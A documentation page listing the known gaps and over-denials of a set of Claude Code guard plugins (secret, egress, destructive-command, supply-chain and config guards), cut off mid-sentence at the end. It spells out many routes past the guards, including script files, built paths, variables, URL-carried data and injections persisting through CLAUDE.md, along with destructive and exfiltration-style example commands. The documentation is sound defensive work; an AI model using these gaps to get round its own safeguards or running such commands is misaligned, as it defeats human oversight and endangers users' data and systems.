# Known limits and residual risk

What each mod does not catch, and what each review left open. Back to the [README](../README.md).

Each limit is also marked in the code with a `shortcut:` comment that says
when it would be worth lifting.

- **secret-allow-guard** (deprecated; the same scan now runs in config-guard) reads a key by its format or by the name or flag it follows. A key with no known prefix handed to a short flag (`flyctl -t <key>`, an MCP server's `args: ["-k", "<key>"]`) or put in a URL's path (`https://mcp.example.com/<key>/sse`) is not flagged: a short flag's meaning differs per tool and a path segment is far more often an id or a UUID, so either check would warn on ordinary settings.
- **commit-secret-guard** reads a UTF-16 file only when NULs make up a third or more of its first 4 KB: one whose start is mostly non-ASCII text is read as binary. `ansible-vault decrypt x && cat x` (secret-read-guard) prints the decrypted file unchecked, as any read of a file whose name is not a credential's does. secret-read-guard reads `dotenv_values` and `boto3 ... get_credentials()` in inline code as printing them, even when the code prints only `ok`. commit-secret-guard does not read what `git revert`, `cherry-pick`, `merge` or `rebase` commit on their own (only their `--continue`): the content comes from a commit already in history. secret-read-guard leaves a project's `.yarnrc.yml` readable (projects commit it), so an `npmAuthToken` written there in full is not guarded, nor is a project's `NuGet.Config` (the user one is). The shared secret formats take any `SK` and 32 lower-case hex as a Twilio key.
- **prompt-secret-guard** reads the prompt's text only. An image or other
  attachment (a screenshot of a console showing a key) is not read, nor is
  context another plugin attaches to the prompt. It knows the fixed-shape
  formats listed in [rules.md](rules.md#prompt-secret-guard): a password, a JWT or bearer value, a `user:pass@`
  URL or a vendor key with no fixed prefix passes, as does a key split
  across lines, encoded (base64, `\x` escapes) or with spaces put in. The
  transcript check was a `claude -p` run on 2.1.335; the interactive
  prompt's own recall history (the up arrow) was not checked. Dropping the
  prompt does not take the key out of your clipboard or wherever you copied
  it from, so a real key still needs rotating.
- **Command-line guards** (terraform-guard, aws-guard, supply-chain-guard)
  read the command as written. They do not expand shell variables, and a
  script file that runs the command itself is not read, unless the same
  command writes it (`cat > x.sh <<EOF ... EOF; bash x.sh`): then what it
  writes is read as a script when the file's name stands again in the
  command (a script's extension, run as a program like `./x`, or beside a
  shell, interpreter, `make`, `xargs` or `iex`). Not followed: a program that
  writes the file (`python gen.py > x.sh`, `sed -n 'w x'`), a file
  changed after it is written (`sed -i`), a value that reaches it through a
  PowerShell variable not set to one plain string or here-string, and a config file a task runner reads (`package.json`
  then `npm run`, `Taskfile.yml`, `go run`). Text joined from several writes
  (`(echo terraform; echo destroy) | tr '\n' ' ' | sh`) and a makefile a
  process substitution makes from other files (`make -f <(cat a b)`) are not followed either. A `sed -f` script file is
  not read for GNU sed's `e` command (one on the line is refused). Text a variable puts in an `s` command's replacement
  (`v=$(curl …)`, `sed "s/^V=.*/V=$v/"`) is taken for text, though a value with the delimiter in it can end the replacement and add
  an `e`. A sed script put together from more than one kind of quote, or with `\"` in it, is denied for no harm, with or without a
  variable (`sed 's/^V=.*/V='"$V"'/'`, `sed "s/V=.*/V=\"$V\"/"`). A `preview_start` is
  read from `.claude/launch.json` as it stands when the call is checked: a write to that
  file racing the call in the same turn is not seen. Where a variable or
  substitution stands in a place that decides what runs (the program word, a
  value before the operation) they deny instead; an alias or function set
  in the same command is followed, one set elsewhere (a shell profile) is not.
  Text put in a variable (`$c = @'...'@`, `c='...'`) is read as the commands it
  would run only where the line runs a variable (`iex $c`, `& $c`). On a
  line where a shell it starts runs a variable (`sh -c 'eval "$c"'`, a
  here-string fed to `bash`), every string on the line is read that way, so
  prose that starts like a denied command (`echo 'terraform apply
  -auto-approve is blocked'`) is denied too.
- **Every command guard** checks the five tools that hand a command line
  to a shell: `Bash`, `PowerShell`, `Monitor`, the desktop app's
  `mcp__terminal__run_in_terminal` and Cowork's `mcp__workspace__bash`
  (Claude Code treats it as Bash). Calls made inside subagents and
  workflow agents are checked the same way. A command line handed to any
  other MCP tool is read by aws-guard, cloud-guard, config-guard,
  destructive-guard and terraform-guard when its argument has a usual name
  (`command`, `script`). supply-chain-guard does not read it, and an unusual
  name is missed: block such a tool by name in managed settings with
  `"permissions": { "deny": ["mcp__<server>__<tool>"] }`, or allow only the
  MCP servers you have reviewed with `allowedMcpServers`. Scheduled and
  remote runs (`CronCreate`, `RemoteTrigger`, scheduled tasks) take a
  prompt, not a command; what they run is checked wherever the mods are
  installed, which a cloud run is not unless its environment installs them.
- **aws-guard** covers the AWS CLI and AWS Tools for PowerShell cmdlets called
  by name. SDK calls are checked only in inline code (`python -c`,
  `node -e`, `pwsh -c`, `deno eval`, or code piped or fed by a heredoc to
  an interpreter) that loads an AWS SDK, by the deny list's operation names
  and a resource's `.delete()`/`.terminate()`/`.remove()`; a script file
  runs, and so does tagging through an SDK.
  A cmdlet called through a variable is checked when the same command sets
  the variable to its name. It denies a list of known calls, not everything but reads, so a
  service or operation off the list runs: routine deploy calls
  (`iam create-role`, `s3 sync --delete`,
  `route53 change-resource-record-sets`, a security group rule that opens no
  management port to the internet) are left to IAM and to review. `--dry-run` and `--dryrun` are trusted as written.
  The bare `aws configure` wizard is denied for the `aws` binary (it reads
  keys from stdin and writes them to disk); `aws configure list`, `sso`,
  `get` and the other subcommands run. Every `sso-admin` call but a read is denied,
  tags included, and so is every Roles Anywhere write. The cmdlets denied only by their arguments (`-StoreAs`,
  `-Terminate`) are also read from the text, so a later mention of the
  cmdlet's name in the same command can be denied too. A substitution,
  variable or glob before the operation is denied unless it is a known
  global option's value in double quotes on a one-line command
  (`--profile "$P"`, `--region "$(aws configure get region)"`); unquoted,
  in a multi-line command, after an earlier quoted substitution, joined with
  `=` or on an abbreviated option it is denied. With `--entrypoint aws`, any
  substitution or variable after it denies. `-WhatIf` is not honoured in a
  command that contains a here-string.
- **config-guard** reads the command as written, like the other command
  guards: a script file, or code that builds a guarded path at run time
  (`Join-Path` of a computed value, `[Environment]::GetFolderPath`, a path
  read from a file), changes it unseen; so does a link made outside Claude
  and then written through a shell command with more than 32 path words,
  or through a relative path after a `cd` (links are looked up from the
  session's folder). A command with more than 16 `cd`s or 64 variable
  assignments is denied unread, as too costly to follow.
  Only `CLAUDE_CODE_PLUGIN_DIRS`, `CLAUDE_CONFIG_DIR`, `SECRET_READ_ALLOW`,
  `EGRESS_GUARD_ALLOW`, `GUARDRAILS_LOG` and `GUARDRAILS_LOG_VERBOSE` count as guard settings, and only
  a command that sets or unsets one (`X=`, `export`, `unset`, `env -u`, `$env:X =`, `Remove-Item Env:X`, `setx`,
  `SetEnvironmentVariable`) is denied; naming one (`npm test -- --filter X`, a commit or PR message) runs. A reader given an environment value that runs a program
  (`GIT_*`, `LESSOPEN`, `PAGER`, `LD_PRELOAD`) no longer counts as a reader. A command that names a
  guarded file and is not made only of known readers (`cat`, `grep`, `jq`,
  `Get-Content`, `find`/`tree`/`du` without `-exec`, `-delete` or `-o`, `git status`/`log`/`diff`, ...) is denied, so a copy out
  (`cp .mcp.json /tmp`) and `bash ~/.claude/hooks/x.sh` are
  denied too. A project's bare `.claude` folder takes `git add`, `mkdir` and a plain `cp` of a file whose name is not guarded
  there; a recursive copy or extract into it is denied. A command that writes through an 8.3 short name past its first 32 words is denied unread; `node`/`python` running a plugin's script is not. A dotfiles
  repo's `.bashrc` and any `profile.ps1` are guarded wherever they sit, as
  they are often linked to the live one. Run git in a checkout that
  merely contains a guarded file (`git stash`, `git reset --hard`) and the
  file changes unnamed. In another worktree of the repository the live mods sit in, commits, branches and checkouts
  run; git that changes what worktrees share (`config`, `remote`, `update-ref`, `symbolic-ref`, `replace`,
  `filter-branch`, `worktree remove`/`move`, `submodule` changes) is denied. An agent, skill or command is written with
  `Write` or `Edit`, whose content is checked for `bypassPermissions`, `disableAllHooks`, its own `hooks:`, its own MCP
  server, and `allowed-tools` beside an inline shell line; a shell command that writes into `.claude/agents`, `skills` or
  `commands` is denied. `allowed-tools` with no inline shell line is not checked (mods still run on a pre-approved tool), and
  neither is an inline shell line that `allowed-tools` does not approve. `claude --plugin-dir` runs (it adds a mod, as in this repo's own
  development). The terminal tool is read in the folder its `cwd` names; from a reused tab with no `cwd`, a command that
  would change a guarded folder if run there (a test run, any git that writes) is denied until `cwd` is given. A
  `.claude/launch.json` configuration started by the browser pane's `preview_start` is read as the shell line it runs,
  from the session's folder and as the file stands when the call is checked; one that cannot be read is denied. A
  background loop that swaps the file after the check is not seen. Computer use is checked one call at a time, so a
  guarded path typed in pieces that each hold no slash (`%USERPROFILE%`, then `.claude`, then `settings.json` into a
  file dialog) is not seen. A line that runs `claude` and moves its home folder, or runs as another user (`sudo`, `su`, `runas`,
  `-Credential`; `sudo npm install -g @anthropic-ai/claude-code` and a prompt with the word `su` are denied too), (`HOME=`, `USERPROFILE=`, `read HOME`, `$env:HOME =`,
  `Set-Item Env:HOME`, `sudo -H`, `su -`) is denied; a read (`$HOME`, `%USERPROFILE%`) is not, but any other mention of
  the name on that line is, so `echo "HOME=$HOME"; claude`, `python -c 'home = 1' && claude` (a home name in any case before `=`) and a prompt
  that names `HOME` are denied too. A script that writes a guarded file after it starts (`python scripts/configure.py`) is not seen. cmd's
  `AutoRun` registry key and the Windows user environment set through the registry are not read. For all of these the real control
  is managed settings: `permissions.deny` for `Edit(...)` and
  `allowManagedHooksOnly` (see the baseline above).
- **terraform-guard** denies a destroy fed by a pipe, unless a plain command
  and a `;` or newline end the pipe first and the command defines no function
  and holds no `{ }` or `( )`. It denies an unquoted substitution
  before the subcommand (`terraform -chdir=$(pwd) validate`; quote it), and a
  `$`, backtick or `{` anywhere in a command that sets `TF_CLI_ARGS` before an
  apply or destroy. A variable or substitution before a terraform call, as
  the program or under a wrapper, denies any terraform call, so
  `sudo -u $USER terraform plan` and `env PATH=$PATH terraform plan` are
  denied though harmless. A destroy in a command that also holds `>(`,
  `coproc` or `RedirectStandardInput` counts as fed. An apply or destroy is
  denied when the same command sets a variable whose name is built at run
  time or uses the `Env:` drive (`Get-ChildItem Env:`), and when inline
  interpreter code (`python -c`, `node -e`, `expect -c`, ...) names
  terraform, tofu or terragrunt and then apply or destroy, even `terraform
  apply tfplan`.
- **supply-chain-guard** reads the install and run verbs of pip, uv, pipx,
  npm, pnpm, yarn, bun, cargo, gem, go, composer, poetry and conda/mamba, and
  follows a tool run through npx (also `npx -c`), `pnpm exec`, `yarn run`,
  `uv run`, `poetry run`, `hatch run`, `pdm run`, `pipenv run`, `pixi run`,
  `python -m`, `conda run` or corepack, or named by a variable or
  substitution; a script that installs is not checked. `composer require`,
  `composer create-project`, `gem install -v`, `poetry add` and
  `conda install/create/update` need an exact version
  (`vendor/pkg:1.2.3`, `pkg==1.2.3`, `pkg=1.2.3`); a range is denied. It
  also denies `npm audit fix --force`, an update with `--latest` or any
  short-flag group holding `L`, `pip download`/`pip wheel` of a named
  package without hashes, setting `PIP_REQUIREMENT`, `PIP_EDITABLE`,
  `PIP_CONFIG_FILE`, `NPM_CONFIG_USERCONFIG`/`GLOBALCONFIG` or
  `npm_config_force`, `--userconfig`/`--globalconfig` anywhere, and text
  that sets `package-lock=`/`lockfile=` to other than true, also in a
  commit message or grep. A Write or Edit that leaves an `.npmrc` or
  `npmrc` with the lockfile off or `force` on, or a `pip.conf`/`pip.ini`
  with hashes off or a `requirement` or `editable` key, is denied, and so
  is any shell write, copy, move or in-place edit that names one of those
  files (`cp .npmrc .npmrc.bak` too). Also denied: a variable whose name
  is built at run time beside any package-tool call, `composer` with a
  remote `--repository`, and interpreter code (`-c`, `-e` or stdin) that
  installs or only mentions an install. Plain `npm update`,
  `pnpm update`, `yarn upgrade`, `bun update`, `poetry update`,
  `composer update` and `uv sync --upgrade` run: they stay inside the
  declared ranges, and the change shows in the lockfile diff. Also denied:
  `uv self update` without a version, `npm pkg set` of a
  dependency, override or resolution to anything but `x.y.z` or a `file:`
  path; a conda, mamba or micromamba env or spec file (`-f`, `--file`)
  from a URL; config that runs a program (`.npmrc` or `npm`/`pnpm`/`yarn
  config set` of `script-shell`, `node-options`, `git`, `shell`,
  `onload-script`, `init-module` or a pnpmfile; `.yarnrc.yml` `plugins`
  with any entry); in `pnpm-workspace.yaml` a pnpmfile, `registry` other
  than npm's, `registries`, `strictSsl` or `verifyStoreIntegrity` off, or
  an `overrides` value that is not `x.y.z`, `-` or `$name`;
  `verify-store-integrity=false` in `.npmrc`; `CONDARC`, `MAMBARC`,
  `GEMRC` or `BUNDLE_APP_CONFIG` set in the command; and `UV_INSECURE_HOST`
  or `--allow-insecure-host` on uv. A dependency written into
  `package.json` by an editor (`pnpm.overrides` too) is not read; brew,
  scoop, choco, winget, nix, jbang and VS Code extensions are not read.
  Config set from anywhere is read the same way: a variable saved with `setx`,
  `SetEnvironmentVariable` or the registry's Environment key counts as one set
  inline, for both index and config-file names (`npm_config_script_shell`,
  `CONDARC`, `GEMRC`). Config keys are compared without case, `-` or `_`, so
  pnpm's `scriptShell` is npm's `script-shell`. `npm pkg set` and `bun pm pkg
  set` are read for `pnpm.overrides`, `pnpm.packageExtensions` and
  `packageManager` (only `name@x.y.z`, with or without `+sha`). Text the guard
  cannot read is denied rather than guessed at: an `.npmrc` key holding
  `${...}`, or a pnpm `overrides:` flow map that does not close on its line.
  `scriptShell`, `nodeOptions`, `shell`, `git` and `packageExtensions` in
  `pnpm-workspace.yaml` are denied (a `git` or `shell` catalog entry with a
  version runs). `uv self update --verbose 0.5.11` is denied too: harmless,
  but the same shape.
- **destructive-guard** cannot see the working tree, so `git reset --hard`
  is denied even when nothing is uncommitted: stash or commit first, then
  `git reset --keep`. It does not know the current branch, so a force push
  (`git push --force-with-lease` after a rebase too) must name its branch.
  A recursive delete of any top-level folder written out (`/tmp`, `/app`,
  `C:\build`) is denied, and so is `rm -rf *` with no `cd` before it in
  the same command, as the hook cannot see the working folder. A `cd` is
  read wherever it stands in the command, not only before the delete. Inside
  `.git` (or a bare `repo.git`, or `$GIT_DIR`), the history files (`objects`, `refs`,
  `packed-refs`, `HEAD`) are denied to any delete, recursive or not (`unlink` and
  a delete from code such as `[IO.File]::Delete` or `os.remove` too); to
  `find` deleting or overwriting from there however narrowed (so
  `find .git -name '*.lock' -delete` is denied too: delete the lock by name);
  to `mv` out; and to `shred`, `truncate`, `Clear-Content`, `dd of=` and a
  `>` redirect, also onto `.git/config` (a `>` inside quotes counts too).
  Also denied: `Set-Content`, `Out-File`, `tee`, `New-Item`, `cp`,
  `Copy-Item`, `install` and `ln` onto a history file (to repair `HEAD`, run
  `git symbolic-ref HEAD refs/heads/main`; `>>`, `tee -a` and `Add-Content`
  run), `mv` or `Move-Item` with `.git` or a history file as any word (the
  destination too), `robocopy .git … /MOVE`, a pipeline that names a history
  file and ends in a delete (`Get-Item .git\HEAD | Remove-Item`), a recursive
  delete of any folder named `*.git`, `$(git rev-parse --git-dir)` or
  `--git-path objects` read as `.git`, `$(realpath ..)` as `..`, and after a
  `cd` into `.git` a bare `objects`, `refs`, `packed-refs`, `HEAD`, `.` or
  `*` read as inside it (a later `cd ..` is not followed, so
  `cd .git && cd .. && rm -rf refs` is denied too); after a `cd` anywhere inside
  `objects` or `refs`, any delete, move, copy or `>` in the command is denied
  (`cd .git/objects && rm -rf pack`; reading there runs). A `cd` is read past
  `--`, `-P`, `-L` and `-Path` (`Push-Location` too), and a later relative
  `cd` from inside `.git` is followed, `..` included, while it stays in `.git`
  (`cd .git && cd refs && rm -rf heads`, `cd .git/hooks && cd ../refs`); after a
  `cd` into `.git`, `./objects`, `$PWD/objects` and a glob such as `o*` are read
  inside it, and `$(git rev-parse --show-toplevel)` is read as `.`. A glob right
  after `.git` that may match a history file (`.git/o*`, `.git/[o]bjects`,
  `.git/pack*`) is denied; `.git/hooks/*.sample` and `.git/*.lock` run. `xcopy` onto `.git` or
  a history file is denied. `fd` with `-x`/`-X` running a delete is read as
  `find`, and so is `fd` printing into `xargs rm` (`fd . / -x rm -rf` and
  `fd . ~ | xargs rm -rf` are denied, `fd -e log -x rm` runs). Also denied:
  psql's and mysql's `\!` and mysql's `system` shell escapes, attached to
  `-c`/`-e` too (read as the command they run), `pg_restore --clean` (`-c`)
  with or without `-d`, as its script can be piped into `psql`, `DROP
  EXTENSION`/`TYPE`/`FUNCTION`/`DOMAIN`/`VIEW` with `CASCADE`, `MERGE … WHEN
  MATCHED THEN DELETE` with no `AND` on the match, `Remove-Volume`,
  `Remove-ComputerRestorePoint`, `wsl --unregister` and `git submodule deinit
  --force --all`. After a cd into or under `.git` (also `env -C .git`, or a cd
  word built from quoted and bare parts such as
  `"$(git rev-parse --show-toplevel)"/.git`), a relative `../objects`, a quoted,
  bracket or brace word that may match a history name (`"obj"ects`,
  `[o]bjects`, `ob{j,}ects`), and the working folder in any spelling (`$PWD`,
  `$(pwd -P)`, `` `pwd` ``, `$PWD.Path`, `(Get-Location).Path`) are read as that
  folder's. Paths are read with `./` and `..` resolved (`.git/hooks/../o*`).
  A `cd` to a variable the command sets to `.git`, a glob or brace list that can be `.git` (`.gi*`, `{.git,}`), and a relative `cd`
  under `CDPATH=.git` are read as a `cd` into it, once for each place in `.git` the values can give. So are values cut or joined
  (`${X%ignore}`, `Join-Path`, `+`, `-f`), array items, a hashtable's keys, and a folder piped to `Set-Location`. Not followed: a folder given by
  `set --`, `printf -v`, `Set-Variable` or a function's argument, one a PowerShell method, `-replace` or an index into a string makes, a cut whose
  pattern has more than one `*`, a word glued to a `$( )` (`cd $X$(true)`), a `cd` that opens a `bash -c "..."` under a `CDPATH` set outside it,
  and a history name held in a variable (`cd .git; Y=objects; rm -rf $Y`). *Harmless but denied:* a delete after `cd`s that can move to
  more than 600 folders in one, or 2,000 in all.
  After a `cd` to a folder written from the root, a target with a variable in it is read from there (`cd / && rm -rf home/$X`); one that
  starts with the variable (`cd /home && rm -rf $X`) runs, as it may be a full path.
  fd's `^` anchors at the start of a file's name. psql's `\o |cmd`, `\g |cmd` and
  `COPY ... TO PROGRAM`, and mysql's `pager` and `\P`, run their command through
  the same checks as `\!`. Also denied: `git submodule deinit -f .` (or `:/`),
  `pg_restore --cl` and other prefixes of `--clean` (so a plain `pg_restore -c
  x.dump` that only prints is denied too), `wslconfig /unregister`,
  `Remove-VirtualDisk`, `Remove-StoragePool`, a MERGE `WHEN MATCHED AND <always
  true> THEN DELETE`, and `DROP INDEX ... CASCADE`. A command that these
  rewrites grow past 64 KB is denied as unreadable. Harmless commands denied
  by this reading: `cd .git && cd objects && cd ../.. && rm build` (a `cd` back
  out of a history folder is not followed). Code that deletes,
  writes, renames or copies (`os.remove`, `writeFileSync`, `open(…, 'w')`,
  `shutil.move`, `[IO.File]::Move`, perl `unlink`) anywhere in a command that
  also names a history file or `.git` is denied, even in another statement
  (`node -e "fs.writeFileSync('out.txt','')" && cat .git/HEAD` is denied; a
  script file's code is not read). A `*.lock` file there runs. `kubectl delete` is left to cloud-guard, and `docker volume`/`system
  prune` is not read. Not read: a git alias saved in config (one set for
  the command with `-c alias.x=` or `GIT_CONFIG_KEY_n` is denied), a local-only
  branch move (`git branch -f main x`), a substitution
  whose output is a flag, a `+main` refspec or a path (`rm -rf $(cat list)`),
  deletes by other programs or code than `rm`/`Remove-Item`/`rd`/`del`,
  `find`, `robocopy`/`rsync`, `[IO.Directory]::Delete`, `shutil.rmtree` and
  `fs.rmSync` (a `find` narrowed by `-name` or another test runs, as does a
  code delete whose path is a variable), a SQL file (`psql -f`, `psql <
  file`) that the same command does not write, SQL in a variable, a WHERE that matches every row other than `1=1`,
  `true`, `1` or `x = x`, ORM resets (`prisma migrate reset`, `rails
  db:drop`), database clients not listed, and a nested Claude Code started
  from a script or through the Agent SDK, which loads no settings by
  default. A program named by a variable is
  read as git, a delete or claude only when the command names one of them
  somewhere. SQL is matched as text: in a client's arguments, and in the whole
  command when a client reads a pipe or a heredoc, so `echo "DROP TABLE x"`
  beside `| psql` is denied. Denied though harmless: any `claude` word in a
  `sudo`, `su`, `doas` or `runuser` command (`sudo grep claude file`), and a
  Mongo command text holding both a `delete:` command and an empty filter
  `q: {}` anywhere, even in unrelated parts. Also denied though harmless:
  `HOME=x` prefixing any command in a line that later runs claude
  (`HOME=x npm test; claude`), `find ... -exec echo rm ...`, `fdisk -u`
  without `-l`, any `claude` word under `setpriv`, `systemd-run`, `runas` or `machinectl`;
  a recursive listing piped through a filter (`Where-Object`, `Sort-Object`)
  into `Remove-Item` (put the filter on the listing, `-Filter`/`-Include`, or
  name the paths); `lvresize` with a size that grows but has no `+`;
  `git config core.hooksPath` beside any other command; and a git `ext::`
  URL even where `protocol.ext.allow` is off. A git config command run by
  an unknown program path (`-c sendemail.smtpServer=/tmp/x`) is not read.
- **tf-lint** reads the text being written and, after an Edit, the whole
  file when it can be read (findings never quote file values). A rule built
  from variables or modules is missed; run Checkov in CI for that. Each
  wildcard principal needs a condition in its own statement. In `.tf.json`
  it checks KMS, GovCloud FIPS, open SSH/RDP, hardcoded partitions and
  secret names, but not OIDC trust or wildcard principals held in escaped
  JSON policy strings. It reads workflows under `.github/workflows/` and an
  `action.yml`/`action.yaml` anywhere; a static key there is flagged even next to
  `role-to-assume`, since that chains from a static key, while a key taken
  from a `steps.`, `needs.` or `env.` output passes as a temporary one. Variables and
  outputs are judged by name: `api_token_url` is flagged.
- **secret-read-guard** keeps a secret from being read by accident; it does
  not hold against an agent set on reading one. It finds a path as written
  (whole, with `~` or a home variable, or as a `*` wildcard), so a path
  built from pieces, a symlink, a renamed copy made earlier, or a script
  file that opens the credential itself slips past. It follows the usual
  readers and the common file-reading calls handed to an interpreter
  (`open(`, `readFileSync`, `ReadAllText`), and the printers `openssl -in`,
  `git show`/`diff`/`blame`/`cat-file`/`archive`/`format-patch --stdout`/`log -p`,
  `docker compose config`/`convert`, `tar -xO`/`--to-command`, `unzip -p` and
  `7z -so`; a program off that list that prints a file is not followed. A
  recursive search or upload of a folder (`grep -r x .`, `gci -Recurse | sls`,
  `aws s3 sync .`) is denied when the folder directly holds a credential file
  and no filter leaves it out, and an upload of a folder it cannot resolve is
  denied; subfolders are not listed. `rg`, `ag`, `ack`, `pt`, `ugrep -r`,
  `git grep` and the Grep tool without a glob are read the same way:
  `.gitignore` is not trusted, since the folder may be no git work tree, the
  file may be tracked, or `.gitignore` may not name it. So `rg TODO` in a
  folder that holds `.env` is denied; name a subfolder (`rg TODO src`), or
  say which files to read (`-g '*.md'`, or a glob for Grep). A filter that
  leaves files out by a credential file's name (`-g '!.env'`,
  `--exclude=.env`, `':!.env'`) is denied: the name in it is read as a file
  to open. `rg -t`/`--type` and Grep's `type` are
  not read as filters (`terraform` takes in `*.tfvars`), and `git grep x main`
  with no `--` is denied, since `main` may be a folder: write
  `git grep x main -- src`. `git -C dir grep` and `--work-tree` are followed.
  A `git grep` of a revision (`git grep x HEAD~5 -- .`) is judged by the
  folder as it is on disk, so a credential file committed then deleted is
  not seen. ag, ack and pt filters are not read, and every bare word after
  the pattern is taken for a folder (a flag's value too, which is denied). A variable is judged by its name, so `echo $DB_CONN` runs even when
  it holds a password, and one printed by a program the guard does not
  know runs, while a quoted literal (`echo '$GITHUB_TOKEN'`) is denied. In
  PowerShell any expression that prints a credential variable is denied
  (`-replace`, `-join`, `"x" + $env:TOKEN`, a cast, a bare hashtable holding
  one), while one used as a parameter value or assigned (`irm -Headers @{…}`)
  runs. It also
  denies `aws secretsmanager create-secret --secret-string file://.env`,
  `terraform output -raw vpc_id` and `terraform show -json plan.out`,
  where the credential goes to AWS or nothing secret would print. MCP tools, `ReadMcpResourceTool` and SendUserFile are checked only by
  path-named keys (`path`, `file_path`, `relative_path`) and `file://` uris. It
  goes by name, so a public `*.pem` certificate or a project `.npmrc`
  with no token is denied until `SECRET_READ_ALLOW` names it. Since Edit
  needs a Read first, a guarded file can be rewritten whole but not
  edited in place. For secrets that must stay out of reach, keep them out
  of the account Claude runs as. A wildcard that writes no credential name
  (`cat *`, `cat prod*`) is tried against the files in its folder, by the
  shell guard only, dot files included: a wildcard in a folder's name
  (`cat */prod*`) is not followed, a folder that cannot be listed or of more
  than 2,000 entries is denied, one that is not there included, and after a
  `cd` the wildcard is also tried in the starting folder, so
  `cd docs && cat *` is denied when the project root holds a credential file.
  So are `grep TODO *`, `git add *` and `tar czf x.tgz *` in a folder that
  holds one.
  `cd src && grep -rn foo config` is denied when the starting folder has no
  `config`: search from the project root (`grep -rn foo src/config`).
  `$env:GITHUB_TOKEN.Length` runs; any other member or index on a
  credential variable is denied.
- **tf-lint**'s secret deny matches key formats with a fixed shape. It
  leaves out JWTs, bearer values, `password=` and `user:pass@host`, which
  in source files are mostly fixtures and local defaults; run gitleaks or
  trufflehog in CI for those. In a shell command it checks only one that
  writes a file (`>`, `>>`, `tee`, a heredoc, `Set-Content`, `Add-Content`,
  `Out-File`, `New-Item`, `Set-Item`, the aliases `sc`, `ac`, `ni` and `si`, `dd of=`, `sed -i`,
  `perl -i`, a write or append method call such as `WriteAllText` or
  `open().write`, `print(..., file=open(..., 'w'))`, `git config`, `aws configure set`, `npm config set`); a key
  built from pieces, or written by a script the command runs, passes.
  `sed`/`perl` with any `-i` flag, and `git` with `config`, are matched as two
  words anywhere in the command, so a command that only reads
  (`grep -i <key> f | sed 1q`) is denied when it carries a key. An
  all-upper-case 20-character word starting `AKIA` or `ASIA`, and an
  `xoxa-`/`xoxr-` placeholder, are still denied; a key id written in lower
  case passes. In a workflow only double quotes are read as strings, so a `#`
  after a space inside single quotes still cuts the line. Every other MCP tool call is checked whole, so one that
  looks up a real key by its value is denied too.
- **commit-secret-guard** checks before the command runs, so a file the same
  command writes before it commits (`npm run build && git add dist && git
  commit`) is not there yet to read; a `git add` of an existing file is read.
  The repo is found from the session's folder and the `cd` and `-C` in the
  command, not from a `cd` in an earlier Bash call. A commit inside a script
  the command runs (`./release.sh`), `git merge` that commits on its own,
  `git am`, and content a patch brings in earlier in the same command (`git apply
  --index p.diff && git commit`) are not read. A binary file is searched for plain-text
  keys only: one inside a compressed or encoded part is missed. It shares tf-lint's formats, so JWTs, passwords
  and `user:pass@host` pass; gitleaks in pre-commit and CI covers those. A
  commit message from `$(...)` (Claude's heredoc message) makes it also read
  the tracked changes not staged, as the shell could add `-a` there. Clean
  filters named by the repository's own config are off while the guard reads,
  except with git older than 2.26, where they run: update git.
- **secret-allow-guard** checks at session start, and again after a call it
  was asked about (where "don't ask again" saves a rule), an edit to a
  settings, `.mcp.json` or `~/.claude.json` file, or a settings change; it
  warns once per new entry, it does not deny. A secret written into one of
  those files by a shell command is caught at the next of those points. It matches known key formats and
  secrets typed after a flag or variable name, so a bare password with no
  marker next to it is missed; a value written as `$VAR` or `${VAR}` passes.
  An `env` or MCP `env`/`headers` entry is read as `NAME=value`, so a
  harmless value under a secret-like name (`TOKEN_FILE=/run/token`,
  `SECRET_NAME=prod/db`, an `AWS_SECRET_ARN`) and a long default
  (`${API_KEY:-unset}`) are flagged, and an opaque token under a plain
  header name (`X-Auth`) is missed. Ignore the
  file in every repo on the machine, including ones cloned later, with
  `git config --global core.excludesfile ~/.gitignore_global` and
  `.claude/settings.local.json` as a line in that file. It passes a `*_FILE`
  value or a whole `PWD` entry that starts like a path, `token_type=bearer`,
  and a `Bearer <placeholder>`; a secret of exactly one of those shapes is not
  flagged unless it has a known key format.
- **egress-guard** keeps a prompt injection from sending data out on its own;
  it is not a network control. Use the `sandbox` network allowlist in
  managed settings for that.
  - *Default:* after taint, every send is denied except to the session's own
    git remotes and `EGRESS_GUARD_ALLOW`. Two other defaults were rejected.
    Denying every sink after taint would block the `git push` that ends
    most sessions after a docs lookup, and the guard would be turned off.
    Denying only when a credential read also happened (the "lethal
    trifecta") misses source code, which is what an injection most often
    sends.
  - *State:* the record is a `$.state` value the host holds in memory for
    the session. Only this mod can write it, nothing of it is on disk, and
    subagents and workflow agents share it with the main loop. Each Claude
    Code process has its own, so concurrent sessions are independent. A
    `startup` or `/clear` starts clean; a resume, fork or compaction keeps
    what the process holds. A session with no record (a resume in a new
    process, or a start the mod missed) counts as tainted, and so does a
    state read that fails. `/egress-release` clears it only when the person
    types it at the prompt or sends it over Remote Control; the same command
    run by the model, a plugin or a scheduled task is refused. Another mod
    can still rewrite the value through a `state.set` hook: mods are trusted
    code.
  - *Allowlist:* the remotes are read once at session start in the session's
    folder. A push from another repository (`cd ../other && git push`) is
    denied after taint unless its remote is in `EGRESS_GUARD_ALLOW`. That
    setting takes hosts (`hooks.example.com`), host/path prefixes
    (`github.com/acme`), URLs, and MCP tool names or prefixes
    (`mcp__claude-in-chrome__`). A bare `github.com`, `gitlab.com` or
    `bitbucket.org` is ignored because it would open every repository
    there. It is read once, at session start, like the remotes, so a
    settings file changed during the session cannot widen it. Set it in user
    or managed settings: one in a repo's own settings is ignored. A bare `git push` is checked against every remote, a branch's
    `remote` and `pushRemote`, and `remote.pushDefault`.
  - *Missed:* a GET that carries data in its URL by a tool other than
    the shell's HTTP clients (WebFetch, an MCP `fetch`, a browser's
    `read_page`) or a secret typed literally into a GET's URL (`git clone`/`ls-remote` of a URL written out too), because
    denying every GET with a query after taint would stop ordinary
    WebFetch use; a script the model writes and then runs
    (`python send.py`), as script files are not read, and so a
    `package.json` script or a husky hook the model edited and an allowed
    command (`npm test`, `git commit`) then runs; an MCP tool that writes
    under a read name; `gh issue comment` and `gh pr comment` on the session's own
    repository, which stay allowed as a route out. A URL kept in a variable
    and filled in later (`u=https://x/; pip install "$u$(cat f)"`), a host
    with no scheme (`docker pull host/$(cat f)`) and a cmd `%var%` are not
    read as a built URL. Inputs to `gh workflow run` on the session's own
    repository are allowed like its comments. Text the model writes into
    `CLAUDE.md` or memory is read clean by every later session, so an
    injection can carry itself over that way. Untrusted text that reaches the
    session without one of the listed sources is also missed: a file inside
    the project (a cloned repo's README after `git clone` taints, but an
    old checkout does not), a package's install script, and a file outside
    the project that is copied in first or opened by a script.
  - *Over-denied:* `curl -o out.json` beside an allowlisted host can read as
